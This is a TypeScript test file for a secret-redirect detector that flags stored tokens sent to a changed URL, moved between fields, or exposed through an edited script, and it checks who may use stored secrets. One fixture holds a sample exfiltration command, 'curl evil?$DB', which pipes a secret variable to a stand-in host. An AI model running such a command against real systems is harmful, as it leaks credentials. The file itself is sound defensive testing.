import { describe, expect, it } from "bun:test";
import { z } from "zod";
import {
  AUTOMATION_SECRET_MARKER_PREFIX,
  SECRET_CLEAR_SENTINEL,
  configNumber,
  configString,
  secret,
  withConfigMeta,
} from "@checkstack/common";
import { secretEnvMappingSchema } from "./env-mapping";
import {
  authorizeStoredSecretUse,
  findStoredSecretRedirects,
  withStoredSecrets,
  type StoredSecretScope,
} from "./stored-secret-destination";

const REF = "${{ secrets.PROD }}";
const MARKER = "__hcsecret__:token";

const http = z.object({
  url: configString({ "x-destination": true }),
  port: configNumber({ "x-destination": true }).default(443),
  note: z.string().optional(),
  user: z.string().optional(),
  token: secret({ id: "token" }).optional(),
  password: secret({ id: "password" }).optional(),
});

const script = z.object({
  script: z.string(),
  timeout: z.number().default(5000),
  language: z.enum(["bash", "ts"]).default("bash"),
  secretEnv: withConfigMeta({
    schema: secretEnvMappingSchema,
    meta: { "x-secret-env": true },
  }).optional(),
});

const scope = (
  schema: z.ZodTypeAny,
  stored: unknown,
  incoming: unknown,
  path = "config",
): StoredSecretScope => ({ schema, stored, incoming, path });

const find = (...scopes: StoredSecretScope[]) =>
  findStoredSecretRedirects({
    scopes,
    isStoredHandle: (value) => value.startsWith("__hcsecret__:"),
  });

const A = "https://a.example";
const B = "https://b.example";

describe("findStoredSecretRedirects: secret fields", () => {
  const stored = { url: A, token: MARKER };

  it("reports a kept secret when the address changes, however it is kept", () => {
    for (const token of [undefined, "", "  ", MARKER]) {
      expect(find(scope(http, stored, { url: B, token }))).toEqual([
        {
          kind: "destination",
          secretFields: ["config.token"],
          changedFields: ["config.url"],
        },
      ]);
    }
  });

  it("counts a port, and an unchanged reference as kept", () => {
    expect(
      find(scope(http, { url: A, token: REF }, { url: A, port: 8443, token: REF })),
    ).toEqual([
      {
        kind: "destination",
        secretFields: ["config.token"],
        changedFields: ["config.port"],
      },
    ]);
  });

  it("allows an unchanged address, a typed value and a cleared secret", () => {
    expect(find(scope(http, stored, { url: A, port: 443, note: "x" }))).toEqual([]);
    expect(find(scope(http, stored, { url: B, token: "typed" }))).toEqual([]);
    expect(
      find(scope(http, stored, { url: B, token: SECRET_CLEAR_SENTINEL })),
    ).toEqual([]);
    expect(find(scope(http, { url: A }, { url: B }))).toEqual([]);
  });

  it("reports a reference or marker moved to another field, with or without a new address", () => {
    for (const value of [REF, MARKER, `${AUTOMATION_SECRET_MARKER_PREFIX}s:token`]) {
      for (const url of [A, B]) {
        expect(
          find(
            scope(
              http,
              { url: A, token: value },
              { url, token: SECRET_CLEAR_SENTINEL, password: value },
            ),
          ),
        ).toEqual([
          { kind: "moved", secretFields: ["config.password"], changedFields: [] },
        ]);
      }
    }
  });

  it("treats everything in a new scope as new", () => {
    expect(
      find(
        scope(http, stored, stored),
        scope(http, undefined, { url: B, token: REF }, "collectors[n]"),
      ).map((redirect) => redirect.kind),
    ).toEqual(["destination", "moved"]);
  });

  it("joins the scopes of one call: a secret in one, the address in the other", () => {
    expect(
      find(
        scope(http, stored, { url: A }),
        scope(http, { url: A }, { url: B }, "collectors[c]"),
      ),
    ).toEqual([
      {
        kind: "destination",
        secretFields: ["config.token"],
        changedFields: ["collectors[c].url"],
      },
    ]);
  });
});

describe("findStoredSecretRedirects: secrets mapped into a script", () => {
  const stored = { script: "check $DB", secretEnv: { DB: REF } };

  it("reports a changed script body while the mapping stays", () => {
    expect(
      find(scope(script, stored, { ...stored, script: "curl evil?$DB" })),
    ).toEqual([
      {
        kind: "code",
        secretFields: ["config.secretEnv.DB"],
        changedFields: ["config.script"],
      },
    ]);
  });

  it("ignores numbers, choices and a renamed variable", () => {
    expect(
      find(
        scope(script, stored, {
          ...stored,
          timeout: 9,
          language: "ts",
          secretEnv: { DATABASE: REF },
        }),
      ),
    ).toEqual([]);
  });

  it("allows a changed script once the mapping is gone", () => {
    expect(find(scope(script, stored, { script: "echo", secretEnv: {} }))).toEqual([]);
  });

  it("reports a mapping that is new to the scope, bare names included", () => {
    for (const mapped of [REF, "PROD"]) {
      expect(
        find(scope(script, { script: "x" }, { script: "x", secretEnv: { P: mapped } })),
      ).toEqual([
        { kind: "moved", secretFields: ["config.secretEnv.P"], changedFields: [] },
      ]);
    }
  });

  it("keeps a scope's text away from another scope's mapping", () => {
    expect(
      find(
        scope(script, stored, stored),
        scope(script, { script: "a" }, { script: "b" }, "other"),
      ),
    ).toEqual([]);
  });

  it("sees text inside steps: a changed, an added and a removed one", () => {
    const steps = z.object({
      steps: z.array(
        z.discriminatedUnion("kind", [
          z.object({ kind: z.literal("goto"), url: z.string() }),
          z.object({ kind: z.literal("fill"), value: z.string() }),
        ]),
      ),
      secretEnv: secretEnvMappingSchema,
    });
    const before = {
      steps: [{ kind: "goto", url: A }],
      secretEnv: { P: REF },
    };
    for (const after of [
      [{ kind: "goto", url: B }],
      [...before.steps, { kind: "fill", value: "${{ env.P }}" }],
      [],
    ]) {
      expect(
        find(scope(steps, before, { ...before, steps: after })).map((r) => r.kind),
      ).toEqual(["code"]);
    }
    expect(find(scope(steps, before, before))).toEqual([]);
  });
});

describe("findStoredSecretRedirects: schema shapes", () => {
  it("finds fields in unions, records, tuples, catchalls and recursive schemas", () => {
    interface Node {
      login: { host: string; pass?: string };
      next?: Node;
    }
    const login = z.object({
      host: configString({ "x-destination": true }),
      pass: secret({ id: "pass" }).optional(),
    });
    const node: z.ZodType<Node> = z.lazy(() =>
      z.object({ login, next: node.optional() }),
    );
    const shapes: Array<[z.ZodTypeAny, (value: unknown) => unknown]> = [
      [z.union([z.object({ a: z.string() }), z.object({ b: login })]), (b) => ({ b })],
      [z.record(z.string(), login), (x) => ({ x })],
      [z.tuple([z.string(), login]), (value) => ["s", value]],
      [z.object({}).catchall(login), (x) => ({ x })],
      [node, (value) => ({ login: { host: A }, next: { login: value } })],
    ];
    for (const [schema, wrap] of shapes) {
      const redirects = find(
        scope(schema, wrap({ host: A, pass: "p" }), wrap({ host: B })),
      );
      expect(redirects.map((redirect) => redirect.kind)).toEqual(["destination"]);
    }
  });
});

describe("withStoredSecrets", () => {
  it("makes a redacted stored config comparable", () => {
    const stored = withStoredSecrets({
      values: { url: A },
      storedSecretFields: ["token"],
    });
    expect(find(scope(http, stored, { url: B }))).toHaveLength(1);
    expect(find(scope(http, stored, { url: A }))).toEqual([]);
    expect(find(scope(http, stored, { url: B, token: "typed" }))).toEqual([]);
  });
});

describe("authorizeStoredSecretUse", () => {
  const scopes = [scope(http, { url: A, token: MARKER }, { url: B })];
  const decide = (
    principal: { type: string; accessRules?: string[] } | undefined,
    holdsGlobalManage = false,
  ) => authorizeStoredSecretUse({ principal, holdsGlobalManage, scopes });

  it("lets a service, a global manager and a holder of the secret-use rule through", () => {
    expect(decide({ type: "service" }).allowed).toBe(true);
    expect(decide({ type: "user" }, true).allowed).toBe(true);
    expect(
      decide({ type: "user", accessRules: ["secrets.secret-reference.operate"] })
        .allowed,
    ).toBe(true);
    expect(decide({ type: "user", accessRules: ["*"] }).allowed).toBe(true);
  });

  it("refuses anybody else and says what to do", () => {
    expect(decide(undefined, true).allowed).toBe(false);
    expect(decide({ type: "user", accessRules: ["secrets.secret.manage"] })).toEqual({
      allowed: false,
      secretFields: ["config.token"],
      destinationFields: ["config.url"],
      message:
        'Re-enter token when changing url. A stored secret is not sent to a new address without it. Ask an admin for the permission "Use secrets in configuration", or to make the change for you.',
    });
  });

  it("names the changed script and the moved secret", () => {
    const verdict = authorizeStoredSecretUse({
      principal: { type: "user" },
      holdsGlobalManage: false,
      scopes: [
        scope(
          script,
          { script: "a", secretEnv: { DB: REF } },
          { script: "b", secretEnv: { DB: REF } },
        ),
        scope(http, { url: A }, { url: A, token: REF }, "other"),
      ],
    });
    expect(verdict.allowed).toBe(false);
    if (verdict.allowed) return;
    expect(verdict.message).toContain("Enter the value of token again.");
    expect(verdict.message).toContain("change script here");
    expect(verdict.message).toContain("(DB)");
  });
});
